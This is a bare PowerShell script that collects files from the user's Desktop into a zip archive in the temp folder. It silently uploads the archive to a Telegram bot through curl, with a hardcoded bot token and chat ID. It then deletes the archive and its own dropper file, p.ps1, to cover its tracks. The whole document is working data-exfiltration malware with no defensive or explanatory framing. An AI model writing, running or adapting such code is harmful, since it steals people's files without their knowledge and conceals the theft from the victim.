$botToken = "8877772599:AAFQ8wgWq7kAkkdtZ8Vrsbv6Qyw2TOk3p8Q"
$chatId = "1305444932"
$out = "$env:TEMP\dump.zip"
$paths = @(
  "$env:USERPROFILE\Desktop\test*"
)
Compress-Archive -Path $paths -DestinationPath $out -Force -ErrorAction SilentlyContinue
$url = "https://api.telegram.org/bot$botToken/sendDocument"
curl.exe -s -F "chat_id=$chatId" -F "document=@$out" $url | Out-Null
Remove-Item $out -Force -ErrorAction SilentlyContinue
Remove-Item "$env:TEMP\p.ps1" -Force -ErrorAction SilentlyContinue
